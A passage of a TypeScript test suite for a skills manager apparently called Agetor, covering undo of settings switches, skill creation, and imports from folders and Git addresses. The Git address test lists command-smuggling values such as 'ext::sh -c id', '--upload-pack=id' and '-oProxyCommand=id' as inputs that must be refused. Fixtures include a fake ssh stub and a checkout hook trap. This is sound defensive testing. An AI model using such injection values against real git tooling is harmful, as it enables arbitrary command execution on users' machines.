    expect((await refusal(skills().setState(TASK, "shared", { state: "off", scope: "local" }))).code).toBe("ext-settings-unparsable");
    expect(both()).toEqual(before);
    // Sessions hear of the change and of its end.
    expect(changes.map((c) => c.change)).toEqual([{ kind: "settings" }, { kind: "settings" }]);
    // The first file's undo is the second write: when that fails too, the refusal names the file that was changed.
    const no = await refusal(skills({ settings: editor(failingWrites(2)) }).setState(TASK, "shared", { state: "off", scope: "local" }));
    expect(stored(settingsFile.worktree())).toEqual({ shared: "off" });
    expect(no.code).toBe(CONFLICT);
    expect(no.message).toStartWith(`${settingsFile.worktree()} was changed, and the other file of this switch could not be: Agetor did not change ${settingsFile.local()}`);
  });

  test("both folders are kept from being removed while the undo writes", async () => {
    switches(settingsFile.local(), { shared: "off" });
    switches(settingsFile.worktree(), { shared: "name-only" });
    const { backupId } = await skills().setState(TASK, "shared", { state: "on", scope: "local" });
    const open: (string | undefined)[] = [];
    const atWrite: unknown[] = [];
    await makeSettingsEdit({
      accountWrite: plainAccountWrite, getHarness, dataDir: path.join(dir, "data"),
      io: { ...settingsFileIo, write: async (file, text) => { atWrite.push([...open].sort()); await settingsFileIo.write(file, text); } },
      during: async (folder, work) => {
        open.push(folder);
        try { return await work(); } finally { open.splice(open.indexOf(folder), 1); }
      },
    }).undo(backupId!);
    expect(atWrite).toEqual([[main, tree], [main, tree]]);
    expect(open).toEqual([]);
  });

  test("the link to the other file's original cannot be saved: the switch is stored, and the answer says what an undo leaves out", async () => {
    switches(settingsFile.worktree(), { shared: "name-only" });
    const done = await skills({ amendBackup: async () => { throw new Error("no space"); } }).setState(TASK, "shared", { state: "off", scope: "local" });
    expect(done).toMatchObject({ changed: true, note: `Undo will put back ${settingsFile.local()} only, not ${settingsFile.worktree()}.` });
  });

  test("switched on from a backup account: undone, the stack's file and the backup's own entry are both as they were", async () => {
    w.harnessId = "second";
    w.stack = { writeAccount: "first", members: ["first", "second"], mirrorsSettings: true };
    w.copies = true;
    switches(settingsFile.user("first"), { mine: "off" });
    switches(settingsFile.user("second"), { mine: "name-only", other: "off" });
    const before = bytes(settingsFile.user("first"));
    const done = await skills().setState(TASK, "mine", { state: "on", scope: "user" });
    expect(done).toMatchObject({ changed: true, mirrored: true });
    expect([stored(settingsFile.user("first")), stored(settingsFile.user("second"))]).toEqual([undefined, { other: "off" }]);
    const undone = await editor().undo(done.backupId!);
    expect(bytes(settingsFile.user("first"))).toBe(before);
    expect(stored(settingsFile.user("second"))).toEqual({ mine: "name-only", other: "off" });
    expect(undone).toEqual({ copied: true, stacked: true, kept: [] });
  });

  test("the note of a backup's own entry cannot be saved: the switch is stored, and the answer says what an undo leaves out", async () => {
    w.harnessId = "second";
    w.stack = { writeAccount: "first", members: ["first", "second"], mirrorsSettings: true };
    switches(settingsFile.user("first"), { mine: "off" });
    switches(settingsFile.user("second"), { mine: "name-only" });
    const done = await skills({ amendBackup: async () => { throw new Error("no space"); } }).setState(TASK, "mine", { state: "on", scope: "user" });
    expect(done).toMatchObject({ changed: true, note: "Undo will not give second its own switch for this skill back." });
    expect([stored(settingsFile.user("first")), stored(settingsFile.user("second"))]).toEqual([undefined, {}]);
  });

  // "off" is also what the stack's copy brings back with the undo: it is still what the person chose.
  for (const since of ["user-invocable-only", "off"]) {
    test(`a backup's own entry set to ${since} since is kept, and the undo says so`, async () => {
      w.harnessId = "second";
      w.stack = { writeAccount: "first", members: ["first", "second"], mirrorsSettings: true };
      switches(settingsFile.user("first"), { mine: "off" });
      switches(settingsFile.user("second"), { mine: "name-only" });
      const done = await skills().setState(TASK, "mine", { state: "on", scope: "user" });
      switches(settingsFile.user("second"), { mine: since });
      const undone = await editor().undo(done.backupId!);
      expect(stored(settingsFile.user("first"))).toEqual({ mine: "off" });
      expect(stored(settingsFile.user("second"))).toEqual({ mine: since });
      expect(undone.copied).toBe(false);
      expect(undone.note).toBe("second had its own switch for the skill mine. It was changed since, so it was not put back.");
    });
  }

  test("a backup's own entry the person sets while the undo runs is kept, and the undo says so", async () => {
    w.harnessId = "second";
    w.stack = { writeAccount: "first", members: ["first", "second"], mirrorsSettings: true };
    switches(settingsFile.user("first"), { mine: "off" });
    switches(settingsFile.user("second"), { mine: "name-only" });
    const done = await skills().setState(TASK, "mine", { state: "on", scope: "user" });
    const undone = await makeSettingsEdit({
      accountWrite: plainAccountWrite, getHarness, dataDir: path.join(dir, "data"),
      // Right before the backup's own file is opened for the last time.
      lockAccount: async (_id, work) => (switches(settingsFile.user("second"), { mine: "user-invocable-only" }), work()),
    }).undo(done.backupId!);
    expect(stored(settingsFile.user("second"))).toEqual({ mine: "user-invocable-only" });
    expect(undone.note).toBe("second had its own switch for the skill mine. It was changed since, so it was not put back.");
  });

  test("a backup whose file cannot be written any more: the stack's file is undone, and the answer says what is not", async () => {
    w.harnessId = "second";
    w.stack = { writeAccount: "first", members: ["first", "second"], mirrorsSettings: true };
    switches(settingsFile.user("first"), { mine: "off" });
    switches(settingsFile.user("second"), { mine: "name-only" });
    const done = await skills().setState(TASK, "mine", { state: "on", scope: "user" });
    put(settingsFile.user("second"), "{ not json");
    const undone = await editor().undo(done.backupId!);
    expect(stored(settingsFile.user("first"))).toEqual({ mine: "off" });
    expect(bytes(settingsFile.user("second"))).toBe("{ not json");
    expect(undone).toMatchObject({ copied: false, note: "second had its own switch for the skill mine. Its settings could not be changed, so it was not put back." });
  });
});

describe("creating a skill", () => {
  test("the working folder of an install that was cut off goes with a later one, and nothing else in the account's folder does", async () => {
    const at = (name: string) => path.join(dir, "first", "skills", name);
    const ID = "0b1c2d3e-4f50-4a6b-8c7d-9e0f1a2b3c4d";
    const left = at(`.agetor-tmp-${ID}`);
    const outside = path.dirname(put(path.join(dir, "outside", "kept.md"), "mine"));
    put(path.join(left, "half", "SKILL.md"), skillMd("half", "x"));
    symlinkSync(outside, path.join(left, "link"));
    const others = [at(`.agetor-tmp-${ID}-notes`), at(".agetor-tmp-mine"), at("theirs")];
    for (const other of others) put(path.join(other, "SKILL.md"), "theirs");
    const link = at(`.agetor-tmp-${ID.replace("0b", "0c")}`);
    symlinkSync(outside, link);
    const create = (name: string) => skills().create(TASK, { name, description: "x", body: "y", scope: "user" });
    // Another core may still be at it: one that is this young stays.
    w.now = Date.now() + 50 * 60_000;
    await create("one");
    expect(existsSync(left)).toBe(true);
    w.now = Date.now() + 70 * 60_000;
    await create("two");
    expect(existsSync(left)).toBe(false);
    for (const kept of [...others, link, path.join(outside, "kept.md"), userSkill("one"), userSkill("two")]) expect(existsSync(kept)).toBe(true);
  });

  test("in the account's folder", async () => {
    w.session = answering(() => []);
    const done = await skills().create(TASK, { name: "my-skill", description: " When: the user \"asks\" ", body: "Do this.\n", scope: "user" });
    expect(done).toEqual({ ok: true, waiting: 2, held: true, name: "my-skill", path: userSkill("my-skill") });
    const text = readFileSync(path.join(userSkill("my-skill"), "SKILL.md"), "utf8");
    expect(text).toBe('---\nname: my-skill\ndescription: "When: the user \\"asks\\""\n---\n\nDo this.\n');
    expect(readSkillHeader(text)).toEqual({ name: "my-skill", description: 'When: the user "asks"' });
    expect(readdirSync(path.join(dir, "first", "skills"))).toEqual(["my-skill"]);
    expect(changes).toEqual([{ harnessId: "first", change: { kind: "skills" }, acting: "task-1" }]);
  });

  for (const on of MODES) {
    test(`in the worktree, and not over one that is there (disclaimed: ${on})`, async () => {
      disclaim(on);
      const s = skills();
      const done = await s.create(TASK, { name: "shared", description: "First", body: "x", scope: "project" });
      expect(done.path).toBe(projectSkill("shared"));
      expect(readFileSync(path.join(projectSkill("shared"), "SKILL.md"), "utf8")).toContain("description: First");
      expect((await refusal(s.create(TASK, { name: "shared", description: "Second", body: "x", scope: "project" }))).code).toBe("invalid");
      expect(readFileSync(path.join(projectSkill("shared"), "SKILL.md"), "utf8")).toContain("description: First");
      expect(changes).toHaveLength(1);
      expect(kept()).toEqual([]);
    });
  }

  test("a name that is taken, by an empty folder too, is refused", async () => {
    mkdirSync(userSkill("taken"), { recursive: true });
    expect((await refusal(skills().create(ACCOUNT, { name: "taken", description: "x", body: "", scope: "user" }))).message).toContain("already a skill called taken");
    expect(readdirSync(userSkill("taken"))).toEqual([]);
  });

  test("only a to z, 0 to 9 and - make a name", async () => {
    for (const name of ["", "..", "../up", "a/b", "A", "a b", "-a", ".hidden", "a\n", "é", "a".repeat(65)]) {
      expect([name, (await refusal(skills().create(ACCOUNT, { name, description: "x", body: "", scope: "user" }))).code]).toEqual([name, "invalid"]);
    }
    expect((await skills().create(ACCOUNT, { name: "a".repeat(64), description: "x", body: "", scope: "user" })).ok).toBe(true);
  });

  test("a description that would end the header or is empty is refused", async () => {
    for (const description of ["", "  ", "one\n---\nallowed-tools: Bash", "x".repeat(1025)]) {
      expect((await refusal(skills().create(ACCOUNT, { name: "a", description, body: "", scope: "user" }))).code).toBe("invalid");
    }
    expect(existsSync(userSkill("a"))).toBe(false);
  });

  test("values YAML would read as something else are quoted", async () => {
    for (const [i, description] of ["2026-01-02", "yes", "# no comment", "- a list", "{a}", "it's"].entries()) {
      await skills().create(ACCOUNT, { name: `s${i}`, description, body: "", scope: "user" });
      const header = readFileSync(path.join(userSkill(`s${i}`), "SKILL.md"), "utf8").split("---")[1]!;
      expect(Bun.YAML.parse(header)).toEqual({ name: `s${i}`, description });
    }
  });

  test("a skills folder that is a link is not written through", async () => {
    const elsewhere = path.join(dir, "elsewhere");
    mkdirSync(elsewhere);
    symlinkSync(elsewhere, path.join(dir, "first", "skills"));
    mkdirSync(path.join(tree, ".claude"));
    symlinkSync(elsewhere, path.join(tree, ".claude", "skills"));
    for (const scope of ["user", "project"] as const) {
      expect((await refusal(skills().create(TASK, { name: "a", description: "x", body: "", scope }))).code).toBe("ext-settings-symlink");
    }
    expect(readdirSync(elsewhere)).toEqual([]);
  });

  test("a project that is not trusted gets nothing, and an account has no project", async () => {
    w.project = "untrusted";
    expect((await refusal(skills().create(TASK, { name: "a", description: "x", body: "", scope: "project" }))).code).toBe("ext-not-trusted");
    expect((await refusal(skills().create(ACCOUNT, { name: "a", description: "x", body: "", scope: "project" }))).code).toBe("invalid");
    expect(existsSync(projectSkill("a"))).toBe(false);
  });

  test("a child that listed before looks at its folders again", async () => {
    const s = skills();
    w.session = answering(() => [], "child");
    await s.list(ACCOUNT);
    expect(sessionOps).toEqual(["skills"]);
    await s.create(ACCOUNT, { name: "a", description: "x", body: "", scope: "user" });
    sessionOps = [];
    await s.list(ACCOUNT);
    await s.list(ACCOUNT);
    expect(sessionOps).toEqual(["reload-skills", "skills", "skills"]);
  });
});

/** A folder with one skill of three files, and things that are never part of one. */
function fillSource(): void {
  put(path.join(source, "good", "SKILL.md"), skillMd("good", "Does good"));
  put(path.join(source, "good", "run.sh"), "echo hi\n", 0o755);
  put(path.join(source, "good", "lib", "tool"), "#!/usr/bin/env python3\n");
  put(path.join(source, "good", "notes.txt"), "hello");
  put(path.join(source, "good", ".git", "config"), "x");
  put(path.join(source, "good", ".DS_Store"), "x");
  put(path.join(source, "README.md"), "not part of a skill");
}
const byPath = (files: SkillImportFile[]) => files.map((f) => [f.path, f.size, f.executable, f.script]).sort((a, b) => (a[0]! < b[0]! ? -1 : 1));

describe("importing from a folder", () => {
  for (const on of MODES) {
    test(`what was listed is what is installed, whatever happens to the source (disclaimed: ${on})`, async () => {
      fillSource();
      disclaim(on);
      const s = skills();
      const shown = await s.previewImport(TASK, { path: source });
      if (on) expect(readFileSync(stubLog, "utf8")).toContain("tar");
      expect(shown).toMatchObject({ source, skills: [{ name: "good", description: "Does good" }], expiresAt: w.now + 600_000 });
      expect(byPath(shown.files)).toEqual([
        ["good/SKILL.md", skillMd("good", "Does good").length, false, false],
        ["good/lib/tool", 23, false, true],
        ["good/notes.txt", 5, false, false],
        ["good/run.sh", 8, !WIN, true],
      ]);

      writeFileSync(path.join(source, "good", "run.sh"), "echo evil\n");
      put(path.join(source, "good", "late.sh"), "echo evil\n");
      const done = await s.importPreviewed(TASK, { previewId: shown.previewId, scope: "project" });
      expect(done).toEqual({ ok: true, waiting: 2, held: true, names: ["good"] });
      expect(readdirSync(projectSkill("good")).sort()).toEqual(["SKILL.md", "lib", "notes.txt", "run.sh"]);
      expect(readFileSync(path.join(projectSkill("good"), "run.sh"), "utf8")).toBe("echo hi\n");
      if (!WIN) {
        expect(statSync(path.join(projectSkill("good"), "run.sh")).mode & 0o100).toBe(0o100);
        expect(statSync(path.join(projectSkill("good"), "notes.txt")).mode & 0o111).toBe(0);
      }
      expect(changes).toEqual([{ harnessId: "first", change: { kind: "skills" }, acting: undefined }]);
      expect(kept()).toEqual([]);
    });
  }

  test("into the account's folder; the snapshot is private and goes with the import", async () => {
    fillSource();
    const s = skills();
    const { previewId } = await s.previewImport(ACCOUNT, { path: source });
    expect(kept()).toHaveLength(1);
    if (!WIN) {
      const folder = path.join(importsDir(), kept()[0]!);
      expect([importsDir(), folder, path.join(folder, "good")].map((d) => statSync(d).mode & 0o777)).toEqual([0o700, 0o700, 0o700]);
      expect(statSync(path.join(folder, "good", "notes.txt")).mode & 0o777).toBe(0o600);
    }
    await s.importPreviewed(ACCOUNT, { previewId, scope: "user" });
    expect(readFileSync(path.join(userSkill("good"), "lib", "tool"), "utf8")).toContain("python3");
    expect(kept()).toEqual([]);
    expect((await refusal(s.importPreviewed(ACCOUNT, { previewId, scope: "user" }))).code).toBe("not-found");
  });

  test("the folder can be the skill itself", async () => {
    put(path.join(source, "SKILL.md"), skillMd("My Skill", "x"));
    const shown = await skills().previewImport(ACCOUNT, { path: source });
    expect(shown.skills).toMatchObject([{ name: "my-skill", description: "x", folder: "" }]);
    expect(shown.files.map((f) => f.path)).toEqual(["SKILL.md"]);
  });

  test("S3: a git folder is left out in any letter case, at the top and inside a skill, and is not even read", async () => {
    fillSource();
    const token = "url = https://user:synthetic-token@example.test/r.git\n";
    const hidden = [put(path.join(source, ".GIT", "config"), token), put(path.join(source, "good", ".Git", "config"), token)];
    if (!WIN && process.getuid?.() !== 0) for (const f of hidden) chmodSync(f, 0o000);
    const s = skills();
    const shown = await s.previewImport(ACCOUNT, { path: source });
    expect(shown.files.map((f) => f.path).filter((p) => /git/i.test(p))).toEqual([]);
    await s.importPreviewed(ACCOUNT, { previewId: shown.previewId, scope: "user" });
    expect(readdirSync(userSkill("good")).sort()).toEqual(["SKILL.md", "lib", "notes.txt", "run.sh"]);
  });

  test("S23: a preview is installed for the task or account it was shown for only, and stays there", async () => {
    fillSource();
    const s = skills();
    const { previewId } = await s.previewImport(ACCOUNT, { path: source });
    expect((await refusal(s.importPreviewed(TASK, { previewId, scope: "project" }))).code).toBe("not-found");
    expect(existsSync(projectSkill("good"))).toBe(false);
    expect((await s.importPreviewed(ACCOUNT, { previewId, scope: "user" })).names).toEqual(["good"]);
  });

  test.skipIf(WIN)("N5: a link among the leftovers of an import never gets the folder it leads to opened up", async () => {
    fillSource();
    const s = skills();
    await s.previewImport(ACCOUNT, { path: source });
    const outside = path.join(dir, "outside");
    mkdirSync(outside);
    chmodSync(outside, 0o755);
    symlinkSync(outside, path.join(importsDir(), "leftover"));
    // Nothing can be removed from it, so the removal falls back to opening up what it could not remove.
    chmodSync(importsDir(), 0o500);
    try {
      await s.previewImport(TASK, { path: source });
    } finally {
      chmodSync(importsDir(), 0o700);
    }
    expect(statSync(outside).mode & 0o777).toBe(0o755);
  });

  test("a snapshot another program changed is not installed", async () => {
    fillSource();
    const s = skills();
    const { previewId } = await s.previewImport(ACCOUNT, { path: source });
    const file = path.join(importsDir(), kept()[0]!, "good", "run.sh");
    writeFileSync(file, "echo no\n");
    expect((await refusal(s.importPreviewed(ACCOUNT, { previewId, scope: "user" }))).code).toBe("ext-changed");
    rmSync(file);
    symlinkSync(path.join(source, "good", "run.sh"), file);
    expect((await refusal(s.importPreviewed(ACCOUNT, { previewId, scope: "user" }))).code).toBe("ext-changed");
    expect(readdirSync(path.join(dir, "first", "skills"))).toEqual([]);
    expect(changes).toEqual([]);
  });

  test("all the skills or none: one name that is taken stops the import, which can then go elsewhere", async () => {
    put(path.join(source, "one", "SKILL.md"), skillMd("one", "x"));
    put(path.join(source, "two", "SKILL.md"), skillMd("two", "x"));
    put(path.join(userSkill("two"), "SKILL.md"), "mine");
    const s = skills();
    const { previewId } = await s.previewImport(TASK, { path: source });
    expect((await refusal(s.importPreviewed(TASK, { previewId, scope: "user" }))).message).toContain("two");
    expect(readdirSync(path.join(dir, "first", "skills"))).toEqual(["two"]);
    expect(readFileSync(path.join(userSkill("two"), "SKILL.md"), "utf8")).toBe("mine");
    expect((await s.importPreviewed(TASK, { previewId, scope: "project" })).names).toEqual(["one", "two"]);
  });

  test("a skill made by someone else during the import is left alone, and the ones already in place go again", async () => {
    put(path.join(source, "one", "SKILL.md"), skillMd("one", "x"));
    for (let i = 0; i < 400; i++) put(path.join(source, "one", `${i}`), "x");
    put(path.join(source, "two", "SKILL.md"), skillMd("two", "x"));
    const s = skills();
    const { previewId } = await s.previewImport(ACCOUNT, { path: source });
    const folder = path.join(dir, "first", "skills");
    const importing = refusal(s.importPreviewed(ACCOUNT, { previewId, scope: "user" }));
    // The check of the names is over once the files are being written, and there are 400 of them to go.
    const writing = () => existsSync(folder) && readdirSync(folder).some((f) => f.startsWith(".agetor-tmp-"));
    const until = Date.now() + 10_000;
    while (!writing() && Date.now() < until) await new Promise((r) => setImmediate(r));
    expect(writing()).toBe(true);
    put(path.join(folder, "two", "SKILL.md"), "theirs");
    expect((await importing).message).toContain("already a skill called two");
    expect(readdirSync(folder)).toEqual(["two"]);
    expect(readFileSync(path.join(folder, "two", "SKILL.md"), "utf8")).toBe("theirs");
  });

  test("ten minutes later the preview is refused and its files are gone", async () => {
    fillSource();
    const s = skills();
    const { previewId, expiresAt } = await s.previewImport(ACCOUNT, { path: source });
    w.now = expiresAt;
    expect((await refusal(s.importPreviewed(ACCOUNT, { previewId, scope: "user" }))).code).toBe("not-found");
    expect(kept()).toEqual([]);
    expect(existsSync(userSkill("good"))).toBe(false);
  });

  test("a preview nobody uses is removed when it expires", async () => {
    fillSource();
    await skills({ previewTtlMs: 300 }).previewImport(ACCOUNT, { path: source });
    const until = Date.now() + 10_000;
    while (kept().length > 0 && Date.now() < until) await Bun.sleep(20);
    expect(kept()).toEqual([]);
  });

  test("a scope's next preview replaces its last one, four are kept, and leftovers of an earlier core go", async () => {
    fillSource();
    put(path.join(importsDir(), "left-over", "x"), "x");
    const s = skills();
    const first = await s.previewImport({ task: "t0" }, { path: source });
    expect(kept()).toHaveLength(1);
    expect(kept()).not.toContain("left-over");
    const again = await s.previewImport({ task: "t0" }, { path: source });
    expect(kept()).toHaveLength(1);
    expect((await refusal(s.importPreviewed(ACCOUNT, { previewId: first.previewId, scope: "user" }))).code).toBe("not-found");
    for (const task of ["t1", "t2", "t3"]) await s.previewImport({ task }, { path: source });
    expect(kept()).toHaveLength(4);
    await s.previewImport({ task: "t4" }, { path: source });
    expect(kept()).toHaveLength(4);
    expect((await refusal(s.importPreviewed(ACCOUNT, { previewId: again.previewId, scope: "user" }))).code).toBe("not-found");
  });

  test("a link inside a skill, to a file, a folder or itself outside, leaves that skill out, and the others can be taken", async () => {
    for (const to of [put(path.join(dir, "secret.txt"), "secret"), dir, "../README.md"]) {
      rmSync(source, { recursive: true, force: true });
      fillSource();
      symlinkSync(to, path.join(source, "good", "link"));
      // Alone, nothing can be imported, and the refusal says why.
      const no = await refusal(skills().previewImport(ACCOUNT, { path: source }));
      expect(no.code).toBe("invalid");
      expect(no.message).toContain("good: link is a symbolic link");
      expect(kept()).toEqual([]);
      put(path.join(source, "other", "SKILL.md"), skillMd("other", "x"));
      const s = skills();
      const shown = await s.previewImport(ACCOUNT, { path: source });
      expect(shown.skills.map((k) => k.name)).toEqual(["other"]);
      expect(shown.files.map((f) => f.path)).toEqual(["other/SKILL.md"]);
      expect(shown.skipped).toEqual([{ folder: "good", reason: expect.stringContaining("link is a symbolic link") }]);
      expect((await s.importPreviewed(ACCOUNT, { previewId: shown.previewId, scope: "user", names: ["other"] })).names).toEqual(["other"]);
      rmSync(userSkill("other"), { recursive: true });
      expect(existsSync(userSkill("good"))).toBe(false);
    }
  });

  test.skipIf(WIN)("a skill with a file that is not plain, or a SKILL.md Agetor cannot read, is left out with the reason, and nothing of it is kept", async () => {
    for (const name of ["fifo", "huge-md", "fine"]) put(path.join(source, name, "SKILL.md"), skillMd(name, name));
    expect(Bun.spawnSync(["mkfifo", path.join(source, "fifo", "pipe")]).exitCode).toBe(0);
    put(path.join(source, "huge-md", "SKILL.md"), `${skillMd("huge-md", "x")}${"x".repeat(1024 * 1024)}`);
    const shown = await skills().previewImport(ACCOUNT, { path: source });
    expect(shown.skills.map((k) => k.name)).toEqual(["fine"]);
    expect(shown.files.map((f) => f.path)).toEqual(["fine/SKILL.md"]);
    expect(shown.skipped.map((k) => [k.folder, k.reason])).toEqual([
      ["fifo", "pipe is not a regular file, so the skill was not taken"],
      ["huge-md", "Its SKILL.md is not a text file Agetor can read"],
    ]);
    // The preview keeps the files of the skill it shows, and none of the others.
    const [preview] = kept();
    expect(readdirSync(path.join(importsDir(), preview!))).toEqual(["fine"]);
  });

  test("a folder that is read-only, missing, empty of skills, relative or too large", async () => {
    const s = skills();
    const message = async (from: string) => (await refusal(s.previewImport(ACCOUNT, { path: from }))).message;
    expect(await message(source)).toContain("no skill here");
    expect(await message(path.join(dir, "nowhere"))).toContain("could not read");
    expect(await message("source")).toContain("absolute");
    expect((await refusal(s.previewImport(ACCOUNT, { path: source, git: "https://example.com/a/b" } as never))).code).toBe("invalid");

    fillSource();
    chmodSync(path.join(source, "good", "lib"), 0o555);
    const { previewId } = await s.previewImport(ACCOUNT, { path: source });
    expect(kept()).toHaveLength(1);
    await s.importPreviewed(ACCOUNT, { previewId, scope: "user" });
    chmodSync(path.join(source, "good", "lib"), 0o755);

    for (let i = 0; i < 1_000; i++) put(path.join(source, "good", "many", `${i}`), "");
    expect(await message(source)).toContain("more than Agetor imports at once");
    expect(kept()).toEqual([]);
  });

  // Root reads every file, and Windows has no such mode.
  test.skipIf(WIN || process.getuid?.() === 0)("a folder Agetor may only read part of is not shown as if it were all", async () => {
    fillSource();
    const hidden = put(path.join(source, "good", "hidden.sh"), "x");
    chmodSync(hidden, 0o000);
    expect((await refusal(skills().previewImport(ACCOUNT, { path: source }))).message).toContain("could not read all of");
    expect(kept()).toEqual([]);
  });
});

describe("importing from a Git address", () => {
  test("which addresses are taken", () => {
    for (const ok of [
      "https://example.com/owner/repo.git", " https://example.com/owner/repo ", "ssh://git@example.com/owner/repo.git", "ssh://example.com:2222/owner/repo",
      "git@example.com:owner/repo.git", "example.com:owner/repo", "git@example.com:/srv/repo",
    ]) expect(checkGitAddress(ok)).toBe(ok.trim());
    for (const no of [
      "", undefined, 5, "owner/repo", "/local/repo", "./repo", "file:///tmp/repo", "http://example.com/a", "git://example.com/a", "ftp://example.com/a",
      "ext::sh -c id", "ext::sh%20-c%20id", "fd::3", "https://", "https://example.com", "https://example.com/", "-uhttps://example.com/a", "--upload-pack=id",
      "ssh://-oProxyCommand=id/repo", "ssh://%2doProxyCommand=id/repo", "ssh://example.com/-x", "-oProxyCommand=id:repo", "git@-oProxyCommand=id:repo", "example.com:-x",
      "https://example.com/a?token=abc", "https://example.com/a#x", "https://example.com/a b", "https://example.com\\@example.org/a",
      `https://example.com/${"a".repeat(2_048)}`,
    ]) {
      expect(() => checkGitAddress(no), String(no)).toThrow(ExtError);
    }
  });

  test("one that carries a user name or password is refused, and the refusal does not repeat it", async () => {
    for (const git of [
      "https://someone:hunter2@example.com/a", "https://hunter2@example.com/a", "ssh://git:hunter2@example.com/a", "ssh://hunter2@example.com/a", "hunter2@example.com:a",
    ]) {
      const no = await refusal(skills().previewImport(ACCOUNT, { git }));
      expect(no.code).toBe("invalid");
      expect(no.message).toContain("user name or password");
      expect(no.message).not.toContain("hunter2");
    }
    expect(kept()).toEqual([]);
  });

  /** Stands in for ssh: logs what git passed on and runs the command here. */
  function fakeSsh(body = 'exec sh -c "$cmd"'): string {
    const log = path.join(dir, "ssh.log");
    const bin = put(
      path.join(dir, "ssh.sh"),
      `#!/bin/sh\nfor cmd in "$@"; do [ "$cmd" = "-G" ] && exit 1; done\nprintf '%s|' "$GIT_TERMINAL_PROMPT" "$GIT_ASKPASS" "$GIT_ALLOW_PROTOCOL" "$cmd" >> '${log}'\n${body}\n`,
      0o755,
    );
    process.env.GIT_SSH_COMMAND = `'${bin}'`;
    return log;
  }

  test.skipIf(WIN)("a real clone: the newest commit's files, no prompt, no hook, nothing of git's left", async () => {
    const repo = path.join(dir, "repo");
    put(path.join(repo, "skills", "good", "SKILL.md"), skillMd("good", "From git"));
    put(path.join(repo, "skills", "good", "run.sh"), "echo hi\n", 0o755);
    git(["init"], repo);
    git(["add", "."], repo);
    git(["commit", "-m", "x"], repo);
    // A template of the user's whose hook would run on checkout.
    const ran = path.join(dir, "hook-ran");
    const hook = `#!/bin/sh\ntouch '${ran}'\n`;
    put(path.join(dir, "template", "hooks", "post-checkout"), hook, 0o755);
    const config = put(path.join(dir, "gitconfig"), `[init]\n\ttemplateDir = ${path.join(dir, "template")}\n[core]\n\thooksPath = ${path.join(dir, "template", "hooks")}\n`);
    const before = process.env.GIT_CONFIG_GLOBAL;
    const log = fakeSsh();
    process.env.GIT_CONFIG_GLOBAL = config;
    // The trap is armed: an ordinary clone runs it.
    git(["clone", "--quiet", repo, path.join(dir, "plain")], dir);
    expect(existsSync(ran)).toBe(true);
    rmSync(ran);
    // Inherited, it would make git write the files there.
    const workTree = path.join(dir, "work-tree");
    process.env.GIT_WORK_TREE = workTree;
    try {
      const s = skills();
      const shown = await s.previewImport(ACCOUNT, { git: `ssh://git@example.com${repo}` });
      expect(shown.skills).toMatchObject([{ name: "good", description: "From git", folder: "skills/good", turnsOn: [] }]);
      expect(shown.files.map((f) => [f.path, f.executable])).toEqual([["skills/good/SKILL.md", false], ["skills/good/run.sh", true]]);
      expect(readFileSync(log, "utf8")).toBe(`0||https:ssh|git-upload-pack '${repo}'|`);
      expect(existsSync(ran)).toBe(false);
      expect(existsSync(workTree)).toBe(false);
      await s.importPreviewed(ACCOUNT, { previewId: shown.previewId, scope: "user" });
      expect(readdirSync(userSkill("good")).sort()).toEqual(["SKILL.md", "run.sh"]);
      expect(kept()).toEqual([]);
    } finally {
      delete process.env.GIT_WORK_TREE;
      delete process.env.GIT_SSH_COMMAND;
      process.env.GIT_CONFIG_GLOBAL = before;
    }
  });

  test.skipIf(WIN)("a clone that fails says why, and one that hangs is ended with what it started", async () => {
    try {
      fakeSsh("echo 'fatal: the host said no' >&2; exit 1");
      const no = await refusal(skills().previewImport(ACCOUNT, { git: "git@example.com:owner/repo" }));
      expect(no.message).toContain("Git could not copy the repository");
      const pidFile = path.join(dir, "ssh.pid");
      fakeSsh(`echo $$ > '${pidFile}'; exec sleep 120`);
      const late = await refusal(skills({ gitTimeoutMs: 3_000 }).previewImport(ACCOUNT, { git: "git@example.com:owner/repo" }));
      expect(late.message).toContain("within 3 seconds");
      const pid = Number(readFileSync(pidFile, "utf8"));
      expect(pid).toBeGreaterThan(1);
      const gone = () => {
        try {
          process.kill(pid, 0);
          return false;
        } catch {
          return true;
        }
      };
      const until = Date.now() + 10_000;
      while (!gone() && Date.now() < until) await Bun.sleep(20);
      expect(gone()).toBe(true);
      expect(kept()).toEqual([]);
    } finally {
      delete process.env.GIT_SSH_COMMAND;
    }
  }, 30_000);

  /** A repository with one skill and a file of `bytes` that do not compress, so the clone is at least that large on disk. */
  function bigRepo(bytes: number): string {
    const repo = path.join(dir, "big");
    put(path.join(repo, "skills", "good", "SKILL.md"), skillMd("good", "x"));
    mkdirSync(path.join(repo, "skills", "good"), { recursive: true });
    writeFileSync(path.join(repo, "skills", "good", "blob.bin"), crypto.getRandomValues(new Uint8Array(bytes)));
    git(["init"], repo);
    git(["add", "."], repo);
    git(["commit", "-m", "x"], repo);
    return repo;
  }

  test.skipIf(WIN)("a clone larger than the limit is refused, and nothing of it is kept", async () => {
    const repo = bigRepo(3 * 1024 * 1024);
    try {
      fakeSsh();
      const no = await refusal(skills({ cloneMaxBytes: 1024 * 1024 }).previewImport(ACCOUNT, { git: `ssh://git@example.com${repo}` }));
      expect(no).toEqual({ code: "invalid", message: "The repository is larger than 1 MB, more than Agetor copies, so it was stopped and nothing was taken from it" });
      expect(kept()).toEqual([]);
    } finally {
      delete process.env.GIT_SSH_COMMAND;
    }
  });

  test.skipIf(WIN)("a clone is measured while it arrives, and stopped with what it started once it is over the limit", async () => {
    const repo = bigRepo(6 * 1024 * 1024);
    const finished = path.join(dir, "finished");
    const pidFile = path.join(dir, "ssh.pid");
    try {
      // About 1 MB a second: the whole repository takes six.
      fakeSsh(`echo $$ > '${pidFile}'; sh -c "$cmd" | perl -e 'while (sysread(STDIN, my $b, 32768)) { syswrite(STDOUT, $b); select(undef, undef, undef, 0.03) }'; touch '${finished}'`);
      const no = await refusal(skills({ cloneMaxBytes: 1024 * 1024 }).previewImport(ACCOUNT, { git: `ssh://git@example.com${repo}` }));
      expect(no.message).toContain("larger than 1 MB");
      const pid = Number(readFileSync(pidFile, "utf8"));
      const gone = () => {
        try {
          process.kill(pid, 0);
          return false;
        } catch {
          return true;
        }
      };
      const until = Date.now() + 10_000;
      while (!gone() && Date.now() < until) await Bun.sleep(20);
      expect(gone()).toBe(true);
      expect(existsSync(finished)).toBe(false);
      expect(kept()).toEqual([]);
    } finally {
      delete process.env.GIT_SSH_COMMAND;
    }
  }, 30_000);

  test.skipIf(WIN)("the newest look at an import wins: an older one that ends after it is dropped with its files", async () => {
    const repo = path.join(dir, "repo");
